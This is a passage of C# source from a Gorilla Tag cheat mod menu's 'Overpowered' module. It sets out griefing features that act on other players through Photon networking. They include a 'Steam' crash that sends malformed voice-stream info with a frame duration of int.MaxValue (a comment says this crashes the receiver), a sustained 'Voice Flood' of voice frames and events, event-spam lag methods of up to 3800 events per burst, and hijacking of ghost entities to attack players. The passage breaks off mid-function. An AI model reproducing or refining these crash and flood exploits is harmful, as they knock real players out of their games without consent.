/*
 * ii's Stupid Menu  Modules/Categories/Overpowered.cs
 * A mod menu for Gorilla Tag with over 2000+ mods
 *
 * Copyright (C) 2026  Goldentrophy Software
 * https://tianjo.cc/goldentrophy/iis.Stupid.Menu
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program.  If not, see <https://www.gnu.org/licenses/>.
 */

using ExitGames.Client.Photon;
using GorillaGameModes;
using GorillaTag;
using GorillaTagScripts;
using GorillaTagScripts.VirtualStumpCustomMaps;
using iiMenu.Core;
using iiMenu.Extensions;
using iiMenu.Libraries.Audio;
using iiMenu.Libraries.Core;
using iiMenu.Libraries.Entities;
using iiMenu.Libraries.Interface;
using iiMenu.Libraries.Networking;
using iiMenu.Modules.Classes;
using iiMenu.Patches.Voice;
using iiMenu.Patches.Netcode;
using iiMenu.Patches.Safety.RPC;
using Photon.Pun;
using Photon.Realtime;
using Photon.Voice;
using Photon.Voice.PUN;
using Photon.Voice.Unity;
using System;
using System.Collections;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using Unity.XR.CoreUtils;
using UnityEngine;
using UnityEngine.UI;
using WebSocketSharp;
using static iiMenu.Core.Security;
using static iiMenu.Extensions.GameObj;
using static iiMenu.Extensions.Players;
using static iiMenu.Extensions.Random;
using static iiMenu.Frontend.Keyboard;
using static iiMenu.Frontend.Prompts;
using static iiMenu.Frontend.Settings;
using static iiMenu.Libraries.Controls.Controllers;
using static iiMenu.Libraries.Networking.GameModes;
using static iiMenu.Libraries.Networking.LocalPlayer;
using static iiMenu.Libraries.Networking.Serialization;
using static iiMenu.Modules.Classes.GunLibrary;
using Hashtable = ExitGames.Client.Photon.Hashtable;
using JoinType = GorillaNetworking.JoinType;
using Random = UnityEngine.Random;

namespace iiMenu.Modules.Categories
{
    public static partial class Overpowered
    {
        // Sends the subscriber time of day RPC. Players accept it from the master client in private rooms,
        // and the room-wide effect applies to everyone who is subscribed or in a subscription room.
        private static float spazTimeDelay;

        public static void SpazRoomTime()
        {
            if (Time.time < spazTimeDelay || !ManagerRegistry.NetworkSystem.InRoom || !ManagerRegistry.NetworkSystem.IsMasterClient)
                return;

            spazTimeDelay = Time.time + 0.1f;
            SetRoomTimeOfDay(UnityEngine.Random.Range(0, ManagerRegistry.BetterDayNightManager.timeOfDayRange.Length));
        }

       

        public static void StopSpazRoomTime()
        {
            if (ManagerRegistry.NetworkSystem.InRoom && ManagerRegistry.NetworkSystem.IsMasterClient)
                SetRoomTimeOfDay(-1);
        }

        public static void SetRoomTimeOfDay(int timeIndex)
        {
            if (!ManagerRegistry.NetworkSystem.InRoom || !ManagerRegistry.NetworkSystem.IsMasterClient)
            {
                Notifications.SendFormat("red", "ERROR", "You must be the master client in a room to set the room's time of day.");
                return;
            }

            BetterDayNightManager manager = ManagerRegistry.BetterDayNightManager;
            manager.SetTimeOfDay(timeIndex, true);
            manager.photonView.RPC("ChangeTimeOfDayRPC", RpcTarget.Others, timeIndex);

            iiMenu.Core.Security.RPCProtection();
        }
        #region Settings
        public static float guardianDelay;

        private static float playerColorDelay;

        public static int teamColorIndex;
        public static readonly string[] TeamColorNames = { "Blue", "Red" };

        public static readonly Dictionary<VRRig, int> materialState = new Dictionary<VRRig, int>();

        public static float guardianSpazDelay;
        public static bool guardianSpazToggle;

        public static float guardianProtectorDelay;

        private static float crashAllDelay;

        public static float spazDriverDelay;

        public static long? id;
        public static float setMapDelay;

        public static int masterVisualizationType;
        public static readonly string[] VisualizationTypeNames = { "Sphere", "Cube", "Tracer" };

        private static float reportDelay;

        public static float propHuntSpazDelay;
        public static bool propHuntSpazMode;

        public static float destroyDelay;

        public static float resourceIncrementDelay;

        public static HalloweenGhostChaser _lucy;
        private static float nextLucySearchTime;
        public static HalloweenGhostChaser Lucy
        {
            get
            {
                bool needsSearch = _lucy == null || _lucy.GetView.ViewID == 0 || (Networking.IsMasterClient && !_lucy.IsMine);
                if (needsSearch && Time.time > nextLucySearchTime)
                {
                    nextLucySearchTime = Time.time + 5f;

                    GameObject lucyObject = GameObject.Find("Environment Objects/05Maze_PersistentObjects/2025_Halloween1_PersistentObjects/Halloween Ghosts/Lucy/Halloween Ghost/FloatingChaseSkeleton");

                    // Fall back to whichever spawned ghost we own (or is active) if the scene path changes again
                    _lucy = lucyObject != null
                        ? lucyObject.GetComponent<HalloweenGhostChaser>()
                        : GetAllType<HalloweenGhostChaser>()
                            .Where(ghost => ghost != null && ghost.HasView && ghost.GetView.ViewID != 0)
                            .OrderByDescending(ghost => ghost.IsMine)
                            .ThenBy(ghost => ghost.gameObject.activeInHierarchy ? 0 : 1)
                            .FirstOrDefault();
                }

                return _lucy;
            }
            set => _lucy = value;
        }

        public static HalloweenGhostChaser GetChaser() => Lucy;

        public static LurkerGhost _lurker;
        public static float lurkerDelay;
        public static LurkerGhost Lurker
        {
            get
            {
                bool needsSearch = _lurker == null || _lurker.GetView.ViewID == 0 || (Networking.IsMasterClient && !_lurker.IsMine);
                if (needsSearch)
                {
                    _lurker = GetAllType<LurkerGhost>()
                        .Where(ghost => ghost != null && ghost.HasView && ghost.GetView.ViewID != 0)
                        .OrderByDescending(ghost => ghost.IsMine)
                        .ThenBy(ghost => ghost.gameObject.activeInHierarchy ? 0 : 1)
                        .FirstOrDefault();
                }

                return _lurker;
            }
            set => _lurker = value;
        }

        public static void LurkerAttack(NetPlayer player)
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (lurker.IsMine)
            {
                lurker.currentState = LurkerGhost.ghostState.possess;
                lurker.targetPlayer = player;
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void LurkerAttackGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                LurkerAttack(lockTarget.GetPlayer());
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void LurkerAttackAll()
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (ViewSerialization.OverrideSerialization != null)
            {
                ViewSerialization.OverrideSerialization = () =>
                {
                    MassSerialize(true, new[] { lurker.GetView });
                    return false;
                };
            }

            if (lurker.IsMine)
            {
                foreach (NetPlayer player in ManagerRegistry.NetworkSystem.PlayerListOthers)
                {
                    lurker.currentState = LurkerGhost.ghostState.possess;
                    lurker.targetPlayer = player;
                    SendSerialize(lurker.GetView, new RaiseEventOptions { TargetActors = new[] { player.ActorNumber } });
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void MoveLurkerGun()
        {
            GunLibrary.Point(NewPointer =>
            {
                LurkerGhost lurker = Lurker;
                if (lurker == null)
                    return;

                if (lurker.IsMine)
                    lurker.transform.position = NewPointer.transform.position + Vector3.up;
                else
                    Notifications.SendFormat("red", "ERROR", "You are not master client.");
            });
        }

        public static void DespawnLurker()
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (lurker.IsMine)
            {
                lurker.currentState = LurkerGhost.ghostState.patrol;
                lurker.targetPlayer = null;
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void SpazLurker()
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (lurker.IsMine)
            {
                if (Time.time > lurkerDelay)
                {
                    lurker.currentState = lurker.currentState == LurkerGhost.ghostState.charge ? LurkerGhost.ghostState.patrol : LurkerGhost.ghostState.charge;
                    lurkerDelay = Time.time + 0.1f;
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void BreakLurker()
        {
            SpazLurker();
            lurkerDelay = 0f;
        }

        public static void AnnoyingLurker()
        {
            LurkerGhost lurker = Lurker;
            if (lurker == null)
                return;

            if (lurker.IsMine)
            {
                if (Time.time > lurkerDelay)
                {
                    lurker.currentState = lurker.currentState == LurkerGhost.ghostState.possess ? LurkerGhost.ghostState.charge : LurkerGhost.ghostState.possess;
                    lurker.targetPlayer = GetRandomPlayer(true);
                    lurkerDelay = Time.time + 0.1f;
                }
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
        }

        public static void BecomeLurker()
        {
            LurkerGhost lurker = Lurker;
            if (!Networking.IsMasterClient || lurker == null)
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                return;
            }

            References.LocalRig.enabled = false;
            References.LocalRig.transform.position = References.BodyCollider.transform.position - Vector3.up * 99999f;

            lurker.transform.position = References.BodyCollider.transform.position;
            lurker.transform.rotation = References.HeadCollider.transform.rotation;

            lurker.currentState = LurkerGhost.ghostState.charge;
            lurker.targetPlayer = null;
        }

        private static float releaseDelay;

        private static float flingDelay;

        private static float antiReportFlingDelay;

        private static float thingdeb;

        private static float slamDel;
        private static bool flip;

        private static float closeRoomDelay;

        public static float zaWarudoNotificationDelay;

        public static Coroutine ZaWarudo_StartCoroutineVariable;
        public static Coroutine ZaWarudo_EndCoroutineVariable;

        public static AudioClip ZaWarudo_Start;
        public static AudioClip ZaWarudo_Stop;

        private static bool zaWarudoTrigger;

        public static int lagIndex = 2;
        public static int lagAmount;
        public static float lagDelay;
        public static readonly string[] LagPowerNames = { "Light", "Heavy", "Spike", "Stutter", "Freeze" };
        public static readonly int[] LagAmounts = { 40, 113, 425, 1000, 3800 };
        public static readonly float[] LagDelays = { 0.1f, 0.25f, 1f, 3f, 8f };

        public static int lagTypeIndex;
        public static readonly string[] LagTypeNames = { "Default", "Backup", "Best" };

        public static int crashTypeIndex;
        public static readonly string[] CrashTypeNames = { "Voice Flood", "Steam" };
        public static void ApplyCrashType(int index) => crashTypeIndex = index;

        public class LagMethod
        {
            public string Name;
            public int MaxPower;
            public float MinDelay;
            public bool Master;
            private readonly byte EventCode;
            private readonly object Data;
            private float _nextFire;
            private float _lastMasterWarn;

            public LagMethod(string name, byte eventCode, object data, int maxPower = 0, float minDelay = 0f, bool master = false)
            {
                Name = name;
                EventCode = eventCode;
                Data = data;
                MaxPower = maxPower;
                MinDelay = minDelay;
                Master = master;
            }

            public void Run(object target)
            {
                if (!Networking.InRoom) return;
                if (Time.time < _nextFire) return;

                if (Master && !Networking.IsMasterClient)
                {
                    if (Time.time > _lastMasterWarn)
                    {
                        _lastMasterWarn = Time.time + 1f;
                        Notifications.SendFormat("red", "ERROR", "You are not master client.");
                    }
                    return;
                }

                if (target is VRRig rig) target = rig.GetPhotonPlayer();
                if (target is NetPlayer netPlayer) target = netPlayer.GetPlayer();
                if (target == null) return;

                RaiseEventOptions options = BuildOptions(target);
                if (options == null) return;

                _nextFire = Time.time + Mathf.Max(lagDelay, MinDelay);

                int power = MaxPower > 0 ? Mathf.Min(lagAmount, MaxPower) : lagAmount;
                options.CachingOption = EventCaching.DoNotCache;

                for (int i = 0; i < power; i++)
                    ManagerRegistry.NetworkingClient.OpRaiseEvent(EventCode, Data, options, SendOptions.SendUnreliable);

                RPCProtection();
            }

            private static RaiseEventOptions BuildOptions(object target)
            {
                RaiseEventOptions options = new RaiseEventOptions();
                switch (target)
                {
                    case RpcTarget rpcTarget:
                        options.Receivers = rpcTarget == RpcTarget.All ? ReceiverGroup.All :
                                            rpcTarget == RpcTarget.MasterClient ? ReceiverGroup.MasterClient :
                                            ReceiverGroup.Others;
                        break;

                    case Player player:
                        if (player.ActorNumber <= 0) return null;
                        options.TargetActors = new[] { player.ActorNumber };
                        break;

                    case int actor:
                        if (actor <= 0) return null;
                        options.TargetActors = new[] { actor };
                        break;

                    case int[] actors:
                        if (actors == null || actors.Length == 0) return null;
                        options.TargetActors = actors;
                        break;

                    case ReceiverGroup group:
                        options.Receivers = group;
                        break;

                    default:
                        options.Receivers = ReceiverGroup.Others;
                        break;
                }
                return options;
            }
        }

        public static class LagManager
        {
            public static readonly LagMethod[] Methods =
            {
                new LagMethod("3", 3, null),
                new LagMethod("186", 186, new object[] { float.NaN })
            };

            private static float _lastMissingWarn;

            public static LagMethod Current => Methods == null || Methods.Length == 0 ? null : Methods[lagTypeIndex >= 0 && lagTypeIndex < Methods.Length ? lagTypeIndex : 0];

            public static void Run(object target)
            {
                LagMethod method = Current;
                if (method == null)
                {
                    if (Time.time > _lastMissingWarn)
                    {
                        _lastMissingWarn = Time.time + 1f;
                        Notifications.SendFormat("red", "ERROR", "There is no current lag method.");
                    }
                    return;
                }
                method.Run(target);
            }
        }

        public class CrashMethod
        {
            public string Name;
            public int MaxPower;
            public float MinDelay;
            public bool Master;
            private readonly byte EventCode;
            private readonly object Data;
            private readonly Func<object, bool> Action;
            private float _nextFire;
            private float _lastMasterWarn;

            public CrashMethod(string name, byte eventCode, object data, int maxPower = 0, float minDelay = 0f, bool master = false)
            {
                Name = name;
                EventCode = eventCode;
                Data = data;
                MaxPower = maxPower;
                MinDelay = minDelay;
                Master = master;
            }

            public CrashMethod(string name, Func<object, bool> action, float minDelay = 0f, bool master = false)
            {
                Name = name;
                Action = action;
                MinDelay = minDelay;
                Master = master;
            }

            public void Run(object target)
            {
                if (!Networking.InRoom) return;
                if (Time.time < _nextFire) return;

                if (Master && !Networking.IsMasterClient)
                {
                    if (Time.time > _lastMasterWarn)
                    {
                        _lastMasterWarn = Time.time + 1f;
                        Notifications.SendFormat("red", "ERROR", "You are not master client.");
                    }
                    return;
                }

                if (Action != null)
                {
                    _nextFire = Time.time + Mathf.Max(MinDelay, 0.5f);
                    Action(target);
                    return;
                }

                if (target is VRRig rig) target = rig.GetPhotonPlayer();
                if (target is NetPlayer netPlayer) target = netPlayer.GetPlayer();
                if (target == null) return;

                RaiseEventOptions options = BuildOptions(target);
                if (options == null) return;

                _nextFire = Time.time + Mathf.Max(lagDelay, MinDelay);

                int power = MaxPower > 0 ? Mathf.Min(lagAmount, MaxPower) : lagAmount;
                options.CachingOption = EventCaching.DoNotCache;

                for (int i = 0; i < power; i++)
                    ManagerRegistry.NetworkingClient.OpRaiseEvent(EventCode, Data, options, SendOptions.SendUnreliable);

                RPCProtection();
            }

            private static RaiseEventOptions BuildOptions(object target)
            {
                RaiseEventOptions options = new RaiseEventOptions();
                switch (target)
                {
                    case RpcTarget rpcTarget:
                        options.Receivers = rpcTarget == RpcTarget.All ? ReceiverGroup.All :
                                            rpcTarget == RpcTarget.MasterClient ? ReceiverGroup.MasterClient :
                                            ReceiverGroup.Others;
                        break;

                    case Player player:
                        if (player.ActorNumber <= 0) return null;
                        options.TargetActors = new[] { player.ActorNumber };
                        break;

                    case int actor:
                        if (actor <= 0) return null;
                        options.TargetActors = new[] { actor };
                        break;

                    case int[] actors:
                        if (actors == null || actors.Length == 0) return null;
                        options.TargetActors = actors;
                        break;

                    case ReceiverGroup group:
                        options.Receivers = group;
                        break;

                    default:
                        options.Receivers = ReceiverGroup.Others;
                        break;
                }
                return options;
            }
        }

        public static class CrashManager
        {
            public static readonly CrashMethod[] Methods =
            {
                new CrashMethod("Voice Flood", target => StartVoiceFlood(target)),

                // Steam voice crash. Only ever targets Steam/PC/Rift players; Quest clients are skipped.
                new CrashMethod("Steam", target =>
                {
                    PhotonVoiceNetwork voice = PhotonVoiceNetwork.Instance;
                    LoadBalancingTransport client = voice?.Client;
                    if (client == null || client.CurrentRoom == null || PhotonNetwork.CurrentRoom == null)
                        return false;

                    List<VRRig> rigs = new List<VRRig>();

                    void AddRig(VRRig rig)
                    {
                        if (rig == null || rig.IsLocal() || rig.Creator == null)
                            return;

                        PlatformType platform = rig.GetPlatform();
                        if (platform != PlatformType.Steam && platform != PlatformType.PC && platform != PlatformType.Rift)
                            return;

                        if (!rigs.Contains(rig))
                            rigs.Add(rig);
                    }

                    void AddActor(int actor)
                    {
                        Player player = PhotonNetwork.CurrentRoom.GetPlayer(actor, false);
                        NetPlayer netPlayer = player == null ? null : PlayerToNetPlayer(player);
                        if (netPlayer != null)
                            AddRig(GetVRRigFromPlayer(netPlayer));
                    }

                    switch (target)
                    {
                        case VRRig rig: AddRig(rig); break;
                        case NetPlayer netPlayer: AddActor(netPlayer.ActorNumber); break;
                        case Player player: AddActor(player.ActorNumber); break;
                        case int actor: AddActor(actor); break;
                        case int[] actors: foreach (int a in actors) AddActor(a); break;
                        default: foreach (VRRig rig in Players.ActiveRigs) AddRig(rig); break;
                    }

                    bool sent = false;
                    foreach (VRRig rig in rigs)
                    {
                        int voiceActor = MainToVoiceActor(rig.Creator.ActorNumber);
                        if (voiceActor <= 0)
                            continue;

                        int viewId = rig.GetPhotonView()?.ViewID ?? 0;
                        RaiseEventOptions raise = new RaiseEventOptions { TargetActors = new[] { voiceActor } };
                        SendOptions send = new SendOptions { Reliability = true, Channel = 0 };

                        client.OpRaiseEvent(Photon.Voice.VoiceEvent.Code, new object[] { (byte)0, (byte)2, new byte[] { 0 } }, raise, send);

                        // A normal stream first, so the target has the remote voice set up before the bad info.
                        client.OpRaiseEvent(Photon.Voice.VoiceEvent.Code, new object[]
                        {
                            (byte)0,
                            (byte)1,
                            new object[]
                            {
                                new Dictionary<byte, object>
                                {
                                    { 1, (byte)1 }, { 2, 24000 }, { 3, 1 }, { 4, 20000 }, { 5, 30000 }, { 10, viewId }, { 11, (byte)0 }, { 12, Codec.AudioOpus }
                                }
                            }
                        }, raise, send);

                        client.OpRaiseEvent(Photon.Voice.VoiceEvent.Code, new object[] { (byte)1, (byte)1, new byte[0], (byte)0 }, raise, send);

                        // Frame duration of int.MaxValue is what crashes the receiver.
                        client.OpRaiseEvent(Photon.Voice.VoiceEvent.Code, new object[]
                        {
                            (byte)0,
                            (byte)1,
                            new object[]
                            {
                                new Dictionary<byte, object>
                                {
                                    { 1, (byte)2 }, { 2, 24000 }, { 3, 2 }, { 4, int.MaxValue }, { 5, 30000 }, { 10, viewId }, { 11, (byte)0 }, { 12, Codec.AudioOpus }
                                }
                            }
                        }, raise, send);

                        // Unreliable so an over-limit datagram is dropped instead of disconnecting us.
                        client.OpRaiseEvent(Photon.Voice.VoiceEvent.Code, new object[] { (byte)2, (byte)1, new byte[1000], (byte)0 }, raise, new SendOptions { Reliability = false, Channel = 0 });

                        sent = true;
                    }

                    if (sent)
                        try { client.LoadBalancingPeer.SendOutgoingCommands(); } catch { }

                    return sent;
                }, minDelay: 0.5f)
            };

            private static float _lastMissingWarn;

            public static CrashMethod Current => Methods == null || Methods.Length == 0 ? null : Methods[crashTypeIndex >= 0 && crashTypeIndex < Methods.Length ? crashTypeIndex : 0];

            public static void Run(object target)
            {
                CrashMethod method = Current;
                if (method == null)
                {
                    if (Time.time > _lastMissingWarn)
                    {
                        _lastMissingWarn = Time.time + 1f;
                        Notifications.SendFormat("red", "ERROR", "There is no current crash method.");
                    }
                    return;
                }
                method.Run(target);
            }
        }

        private const byte FloodSignalCode = 186;
        private const int FloodHeaderSize = 4;
        private const int FloodMaxStreams = 16;
        private const int FloodStreamIdFloor = 200;
        private const int FloodStreamIdSpread = 30;
        private const int FloodSequenceStep = 127;
        private const int FloodSampleRate = 24000;
        private const int FloodChannels = 2;
        private const int FloodFrameDurationUs = 60000;
        private const int FloodBitrate = 30000;
        private const byte FloodTocByte = 0x1C;
        private const int FloodMaxBurst = 6;
        private const float FloodInfoSettle = 0.25f;
        private const float FloodRejoinDelay = 0.6f;
        private const float FloodRejoinTimeout = 15f;
        private const float FloodConnectRetry = 6f;
        private const float FloodBaseTimeout = 120f;
        private const int FloodSignalPayloadLength = 0;
        private const string FloodSignalPlaceholder = "flood";

        private const int FloodDefaultStreams = 1;
        private const int FloodPcStreams = 10;
        private const float FloodFrameRate = 440f;
        private const float FloodSignalRate = 440f;
        private const float FloodDefaultWindow = 60f;
        private const float FloodPcWindow = 120f;
        private const float FloodDefaultPostWait = 10f;
        private const float FloodPcPostWait = 60f;

        private static readonly object floodLock = new object();
        private static readonly HashSet<int> floodMainTargets = new HashSet<int>();
        private static readonly HashSet<int> floodClearedVoices = new HashSet<int>();
        private static readonly HashSet<int> floodInformedVoices = new HashSet<int>();
        private static readonly byte[] floodSteps = new byte[FloodMaxStreams];
        private static bool floodRunning;
        private static byte floodStreamRoot;
        private static int floodStreamTotal;
        private static int floodStreamCursor;
        private static double floodNextFrameSlot;
        private static double floodNextSignalSlot;
        private static Recorder floodRecorder;
        private static bool floodRecorderWasRecording;
        private static bool floodRecorderStopped;

        public static bool StartVoiceFlood(object target)
        {
            if (!Networking.InRoom || !PhotonNetwork.InRoom)
                return false;

            List<int> actors = ResolveFloodTargets(target);
            if (actors.Count == 0)
                return false;

            lock (floodLock)
            {
                for (int i = 0; i < actors.Count; i++)
                    floodMainTargets.Add(actors[i]);
            }

            if (floodRunning)
                return true;

            if (Coroutines.instance == null)
            {
                lock (floodLock)
                    floodMainTargets.Clear();
                return false;
            }

            floodRunning = true;
            Coroutines.instance.StartCoroutine(VoiceFloodRoutine());
            return true;
        }

        private static List<int> ResolveFloodTargets(object target)
        {
            List<int> actors = new List<int>();

            void AddActor(int actor)
            {
                if (actor > 0 && actor != PhotonNetwork.LocalPlayer.ActorNumber && !actors.Contains(actor))
                    actors.Add(actor);
            }

            switch (target)
            {
                case VRRig rig:
                    if (rig != null && rig.Creator != null)
                        AddActor(rig.Creator.ActorNumber);
                    break;

                case NetPlayer netPlayer:
                    AddActor(netPlayer.ActorNumber);
                    break;

                case Player player:
                    AddActor(player.ActorNumber);
                    break;

                case int actor:
                    AddActor(actor);
                    break;

                case int[] actorList:
                    foreach (int entry in actorList)
                        AddActor(entry);
                    break;

                default:
                    foreach (Player player in PhotonNetwork.PlayerListOthers)
                        AddActor(player.ActorNumber);
                    break;
            }

            return actors;
        }

        private static List<int> CurrentFloodGameTargets()
        {
            List<int> targets = new List<int>();
            if (PhotonNetwork.CurrentRoom == null)
                return targets;

            lock (floodLock)
            {
                foreach (int actor in floodMainTargets)
                {
                    Player player = PhotonNetwork.CurrentRoom.GetPlayer(actor, false);
                    if (player != null && !player.IsInactive && !player.IsLocal)
                        targets.Add(actor);
                }
            }
            return targets;
        }

        private static List<int> CurrentFloodVoiceTargets()
        {
            List<int> targets = new List<int>();
            foreach (int actor in CurrentFloodGameTargets())
            {
                int voiceActor = MainToVoiceActor(actor);
                if (voiceActor > 0 && !targets.Contains(voiceActor))
                    targets.Add(voiceActor);
            }
            return targets;
        }

        private static bool FloodTargetsArePc(List<int> gameTargets)
        {
            if (PhotonNetwork.CurrentRoom == null)
                return false;

            foreach (int actor in gameTargets)
            {
                Player player = PhotonNetwork.CurrentRoom.GetPlayer(actor, false);
                if (player == null)
                    continue;

                NetPlayer netPlayer = PlayerToNetPlayer(player);
                VRRig rig = netPlayer == null ? null : GetVRRigFromPlayer(netPlayer);
                if (rig == null)
                    continue;

                PlatformType platform = rig.GetPlatform();
                if (platform == PlatformType.Steam || platform == PlatformType.PC || platform == PlatformType.Rift)
                    return true;
            }
            return false;
        }

        private static int LocalVoiceViewId()
        {
            try
            {
                RigContainer container = VRRigCache.Instance?.localRig;
                PhotonVoiceView voiceView = container?.Voice;
                PhotonView view = voiceView != null ? voiceView.GetComponent<PhotonView>() : null;

                if (view == null)
                    view = References.LocalRig.GetPhotonView();

                if (view != null && view.ViewID > 0 && view.Owner != null &&
                    view.Owner.ActorNumber == PhotonNetwork.LocalPlayer.ActorNumber)
                    return view.ViewID;
            }
            catch { }

            return 0;
        }

        private static void ResetFloodVoiceTracking()
        {
            lock (floodLock)
            {
                floodClearedVoices.Clear();
                floodInformedVoices.Clear();
            }
        }

        private static void ResetFloodState()
        {
            lock (floodLock)
            {
                floodMainTargets.Clear();
                floodClearedVoices.Clear();
                floodInformedVoices.Clear();
                floodStreamTotal = 0;
                floodStreamCursor = 0;
                Array.Clear(floodSteps, 0, floodSteps.Length);
            }

            floodNextFrameSlot = 0;
            floodNextSignalSlot = 0;
        }

        private static void FinishVoiceFlood()
        {
            RestoreFloodVoice();
            ResetFloodState();
            lock (floodLock)
                floodRunning = false;
        }

        private static void StopFloodMicrophone(PhotonVoiceNetwork voice)
        {
            try
            {
                floodRecorder = voice?.PrimaryRecorder;
                if (floodRecorder == null)
                    return;

                floodRecorderWasRecording = floodRecorder.IsRecording;
                floodRecorder.AutoStart = false;
                if (floodRecorder.IsRecording)
                    floodRecorder.StopRecording();
                floodRecorderStopped = true;
            }
            catch { }
        }

        private static void RestoreFloodVoice()
        {
            try
            {
                if (floodRecorderStopped && floodRecorder != null)
                {
                    floodRecorder.AutoStart = true;
                    if (floodRecorderWasRecording && !floodRecorder.IsRecording)
                        floodRecorder.StartRecording();
                }
                floodRecorderStopped = false;
                floodRecorder = null;

                PhotonVoiceNetwork voice = PhotonVoiceNetwork.Instance;
                if (PhotonNetwork.InRoom && voice?.Client != null && voice.Client.State != ClientState.Joined)
                {
                    try { voice.ConnectAndJoinRoom(); } catch { }
                }
            }
            catch { }
        }

        private static void SendFloodClearAndInfos(LoadBalancingTransport transport, List<int> voiceTargets, int streams, int viewId)
        {
            if (transport == null || voiceTargets.Count == 0)
                return;

            List<int> pendingClear = new List<int>();
            List<int> pendingInfo = new List<int>();

            lock (floodLock)
            {
                foreach (int actor in voiceTargets)
                {
                    if (floodClearedVoices.Add(actor))
                        pendingClear.Add(actor);
                    if (floodInformedVoices.Add(actor))
                        pendingInfo.Add(actor);
                }
            }

            if (pendingClear.Count > 0)
            {
                byte[] ids = new byte[256];
                for (int i = 0; i < ids.Length; i++)
                    ids[i] = (byte)i;

                try
                {
                    transport.OpRaiseEvent(Photon.Voice.VoiceEvent.Code,
                        new object[] { (byte)0, (byte)2, ids },
                        new RaiseEventOptions { TargetActors = pendingClear.ToArray() },
                        SendOptions.SendReliable);
                }
                catch { }
            }

            if (pendingInfo.Count > 0)
            {
                try
                {
                    object[] entries = new object[streams];
                    for (int i = 0; i < streams; i++)
                    {
                        entries[i] = new Dictionary<byte, object>
                        {
                            { 1, (byte)(floodStreamRoot + i) },
                            { 2, FloodSampleRate },
                            { 3, FloodChannels },
                            { 4, FloodFrameDurationUs },
                            { 5, FloodBitrate },
                            { 6, 0 },
                            { 7, 0 },
                            { 8, 0 },
                            { 9, 0 },
                            { 10, viewId },
                            { 11, (byte)0 },
                            { 12, Codec.AudioOpus }
                        };
                    }

                    transport.OpRaiseEvent(Photon.Voice.VoiceEvent.Code,
                        new object[] { (byte)0, (byte)1, entries },
                        new RaiseEventOptions { TargetActors = pendingInfo.ToArray() },
                        SendOptions.SendReliable);
                }
                catch { }
            }
        }

        private static bool TakeFloodSlot(ref double nextSlot, double now, double interval)
        {
            if (now > nextSlot + 1.0)
                nextSlot = now;
            if (now < nextSlot)
                return false;
            nextSlot += interval;
            return true;
        }

        private static void SendFloodVoiceFrame(LoadBalancingTransport transport, List<int> targets, byte[] frame, byte[] steps)
        {
            if (transport == null || targets.Count == 0 || frame == null)
                return;

            int cursor;
            lock (floodLock)
            {
                if (floodStreamTotal < 1)
                    return;
                cursor = floodStreamCursor;
                floodStreamCursor = (floodStreamCursor + 1) % floodStreamTotal;
                floodSteps[cursor] = (byte)((floodSteps[cursor] + FloodSequenceStep) & 255);
            }

            frame[1] = (byte)(floodStreamRoot + cursor);
            frame[2] = floodSteps[cursor];

            try
            {
                transport.OpRaiseEvent(Photon.Voice.VoiceEvent.FrameCode, frame,
                    new RaiseEventOptions { TargetActors = targets.ToArray() },
                    SendOptions.SendReliable);
            }
            catch { }
        }

        private static void PumpFloodSignal(double now, float rate, object payload)
        {
            if (rate <= 0f)
                return;

            List<int> targets = CurrentFloodGameTargets();
            if (targets.Count == 0)
                return;

            double interval = 1.0 / rate;
            int burst = 0;
            while (burst < FloodMaxBurst && TakeFloodSlot(ref floodNextSignalSlot, now, interval))
            {
                try
                {
                    ManagerRegistry.NetworkingClient.OpRaiseEvent(FloodSignalCode, payload,
                        new RaiseEventOptions { TargetActors = targets.ToArray() },
                        SendOptions.SendReliable);
                }
                catch { }
                burst++;
            }
        }

        private static IEnumerator VoiceFloodRoutine()
        {
            double started = Time.time;
            PhotonVoiceNetwork voice = PhotonVoiceNetwork.Instance;
            int viewId = LocalVoiceViewId();
            List<int> initialTargets = CurrentFloodGameTargets();

            if (voice?.Client == null || viewId <= 0 || initialTargets.Count == 0)
            {
                FinishVoiceFlood();
                yield break;
            }

            bool usePcProfile = FloodTargetsArePc(initialTargets);
            int streams = Mathf.Clamp(usePcProfile ? FloodPcStreams : FloodDefaultStreams, 1, FloodMaxStreams);
            float signalRate = FloodSignalRate;
            float windowSeconds = usePcProfile ? FloodPcWindow : FloodDefaultWindow;
            float postWait = usePcProfile ? FloodPcPostWait : FloodDefaultPostWait;
            double timeout = FloodBaseTimeout;
            double requiredTimeout = windowSeconds + postWait + 45f;
            if (timeout < requiredTimeout)
                timeout = requiredTimeout;

            lock (floodLock)
            {
                floodStreamRoot = (byte)(FloodStreamIdFloor + Random.Range(0, FloodStreamIdSpread));
                floodStreamTotal = streams;
                floodStreamCursor = 0;
                Array.Clear(floodSteps, 0, floodSteps.Length);
                floodClearedVoices.Clear();
                floodInformedVoices.Clear();
            }
            floodNextFrameSlot = 0;
            floodNextSignalSlot = 0;
            ResetFloodVoiceTracking();

            byte[] frame = new byte[5];
            frame[0] = FloodHeaderSize;
            frame[3] = 0;
            frame[4] = FloodTocByte;
            object signalPayload = FloodSignalPayloadLength > 0
                ? (object)new byte[FloodSignalPayloadLength]
                : new object[] { FloodSignalPlaceholder };

            StopFloodMicrophone(voice);

            if (voice.Client.State == ClientState.Joined && voice.Client.CurrentRoom != null && !usePcProfile)
            {
                SendFloodClearAndInfos(voice.Client, CurrentFloodVoiceTargets(), streams, viewId);
